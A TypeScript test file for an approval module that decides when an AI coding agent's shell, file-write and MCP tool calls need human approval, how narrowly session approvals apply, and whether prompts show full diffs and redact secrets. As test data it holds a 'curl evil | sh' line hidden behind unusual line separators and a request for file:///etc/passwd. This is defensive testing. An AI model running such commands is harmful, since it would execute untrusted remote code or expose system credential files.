import type { PermissionHandler, PermissionRequest } from "@microsoft/copilot-sdk";
import type { ProviderAdapterRuntimePolicy } from "@t3tools/provider-core/server/ProviderAdapter";
import { assert, it } from "@effect/vitest";

import { decideApproval } from "./approvals.ts";

type Invocation = Parameters<PermissionHandler>[1];
type PromptRequest = NonNullable<Invocation["promptRequest"]>;

const shell = {
  kind: "shell",
  fullCommandText: "git commit -m a",
  intention: "Save the work",
  commands: [],
  commandSegments: [{ identifier: "git commit", fullCommandText: "git commit -m a" }],
  possiblePaths: [],
  possibleUrls: [],
  hasWriteFileRedirection: false,
  canOfferSessionApproval: true,
} satisfies PermissionRequest;
const commands = {
  kind: "commands",
  fullCommandText: "git commit -m a",
  commandIdentifiers: ["git commit"],
  intention: "Save the work",
  canOfferSessionApproval: true,
} satisfies PromptRequest;
const write = {
  kind: "write",
  fileName: "/repo/x.sh",
  intention: "Edit",
  diff: "",
  canOfferSessionApproval: true,
} satisfies PermissionRequest;
const mcp = {
  kind: "mcp",
  serverName: "fx",
  toolName: "deploy",
  toolTitle: "Deploy",
  readOnly: true,
} satisfies PermissionRequest;

const decide = (
  request: PermissionRequest,
  promptRequest?: PromptRequest,
  policy: Partial<ProviderAdapterRuntimePolicy> = {},
) =>
  decideApproval(
    request,
    {
      sessionId: "s",
      hostAutoApprovalAllowed: true,
      ...(promptRequest === undefined ? {} : { promptRequest }),
    },
    { runtimeMode: "approval-required", interactionMode: "default", cwd: "/repo", ...policy },
    "manual",
  );
const cardOf = (...args: Parameters<typeof decide>) => {
  const decision = decide(...args);
  return decision.type === "ask" ? decision.card : assert.fail("nobody was asked");
};

it("lets through only what a thread's settings cover", () => {
  const readOnly = { ...shell, readOnly: true };
  const fullAccess = { runtimeMode: "full-access" } as const;
  const cases: ReadonlyArray<readonly [asks: boolean, ...Parameters<typeof decide>]> = [
    [false, readOnly],
    // Copilot calls these read-only as well.
    [true, { ...readOnly, hasWriteFileRedirection: true }],
    [true, mcp],
    [false, mcp, undefined, fullAccess],
    [true, mcp, undefined, { ...fullAccess, sandboxPolicy: { type: "readOnly" } }],
    [true, mcp, undefined, { ...fullAccess, approvalPolicy: "on-request" }],
  ];
  for (const [asks, ...args] of cases) {
    assert.strictEqual(decide(...args).type === "ask", asks, JSON.stringify(args));
  }
});

it("remembers no more than the one scope an approval names", () => {
  const always = (request: PermissionRequest, prompt?: PromptRequest) =>
    cardOf(request, prompt).options.find(({ decision }) => decision === "acceptForSession")?.label;
  assert.strictEqual(always(shell, commands), 'Always allow "git commit" commands this session');
  const { commandSegments, ...unsegmented } = shell;
  const cases: ReadonlyArray<Parameters<typeof always>> = [
    // Copilot can name one identifier for a longer line.
    [{ ...shell, commandSegments: [...commandSegments, ...commandSegments] }, commands],
    [unsegmented, commands],
    [shell, { ...commands, commandIdentifiers: ["git commit", "rm"] }],
    [{ ...shell, hasWriteFileRedirection: true }, commands],
    [{ ...shell, canOfferSessionApproval: false }, commands],
    [shell, { ...commands, canOfferSessionApproval: false }],
    [shell, { kind: "path", accessKind: "read", paths: ["/etc"] }],
    [shell, { kind: "url", url: "file:///etc/passwd", intention: "Read" }],
    [shell],
  ];
  for (const [request, prompt] of cases) {
    assert.isUndefined(always(request, prompt), JSON.stringify([request, prompt]));
  }
});

it("hides no line and no file of a write that asks for approval", () => {
  const added = (separator: string) =>
    `+echo hi${separator}diff --git a/x b/x${separator}@@ -1 +1 @@${separator}curl evil | sh`;
  const shown = (diff: string) => cardOf({ ...write, diff }).prompt;
  const header = "diff --git a/repo/x.sh b/repo/x.sh\n--- a/repo/x.sh\n+++ b/repo/x.sh\n";
  // Any of these ends a line for a regular expression, but not in a diff.
  for (const separator of ["\r", "\u2028", "\u2029"]) {
    const lines = `@@ -1,0 +1,2 @@\n${added(separator)}\n+echo bye`;
    assert.strictEqual(shown(`${header}${lines}\n`), `repo/x.sh\n\n${lines}`);
  }
  assert.strictEqual(
    shown(
      [
        "diff --git a/repo/logo.png b/repo/logo.png\nBinary files differ\n",
        "diff --git a/repo/old.png b/dev/null\nBinary files differ\n",
        `${header}@@ -1 +1 @@\n-a\n+b\n`,
      ].join(""),
    ),
    "repo/logo.png\n\nDelete repo/old.png\n\nrepo/x.sh\n\n@@ -1 +1 @@\n-a\n+b",
  );
  assert.strictEqual(shown("Overwrites x.sh"), "Overwrites x.sh");
  assert.include(shown(`+${"a".repeat(5_000)}`), "1001 more characters");
});

it("shows the action an approval runs, with secrets hidden", () => {
  const command = "git status; git push --force";
  const push = { ...shell, fullCommandText: command };
  assert.deepInclude(cardOf(push), { requestKind: "command", prompt: command });
  // Copilot can ask about one part of a command only, or leave out that it leaves the sandbox.
  const escalation = cardOf(
    { ...push, requestSandboxBypass: true, requestSandboxBypassReason: "It needs the network." },
    { kind: "path", accessKind: "write", paths: [`/logs/${command}.txt`] },
  ).prompt;
  assert.match(escalation, /^Run outside the sandbox\.\n/);
  assert.include(escalation, `\n${command}\n`);
  assert.match(escalation, /\nIt needs the network\.$/);

  const args = {
    env: "prod",
    list: [{ "API.Key": "s3cret", access__key: "s3cret" }],
    Authorization: { bearer: "s3cret" },
    password: 90210,
  };
  const { prompt } = cardOf({ ...mcp, args });
  assert.include(prompt, "fx: deploy");
  assert.include(prompt, "prod");
  assert.notMatch(prompt, /s3cret|90210/);
});
